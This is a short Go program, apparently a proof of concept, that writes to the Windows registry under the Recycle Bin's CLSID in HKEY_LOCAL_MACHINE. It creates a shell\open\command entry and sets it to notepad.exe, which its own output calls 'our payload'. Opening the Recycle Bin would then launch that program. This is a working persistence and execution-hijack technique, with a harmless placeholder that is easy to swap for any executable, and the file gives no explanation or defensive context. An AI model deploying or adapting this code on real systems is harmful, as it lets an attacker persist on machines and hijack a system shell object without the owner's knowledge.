package main

import (
	"fmt"
	"golang.org/x/sys/windows/registry"
	"log"
)

func main() {
	fmt.Println("Opening registry key...")
	binKey, err := registry.OpenKey(registry.LOCAL_MACHINE, "SOFTWARE\\Classes\\CLSID\\{645FF040-5081-101B-9F08-00AA002F954E}\\shell", registry.WRITE)
	if err != nil {
		fmt.Println("Failed to open registry key:", err)
		log.Fatal(err)
	}
	defer func() {
		err := binKey.Close()
		if err != nil {
			log.Fatalf("Failed to close registry key: %v", err)
		}
	}()

	fmt.Println("Create registry key...")
	k, _, err := registry.CreateKey(binKey, "open\\command", registry.ALL_ACCESS)
	if err != nil {
		fmt.Println("Failed to create registry key:", err)
		log.Fatal(err)
	}

	fmt.Println("Setting notepad.exe as our payload...")
	err = k.SetStringValue("", "notepad.exe")
	if err != nil {
		fmt.Println("Failed to set notepad.exe:", err)
		log.Fatal(err)
	}

	fmt.Println("Process completed!")
}
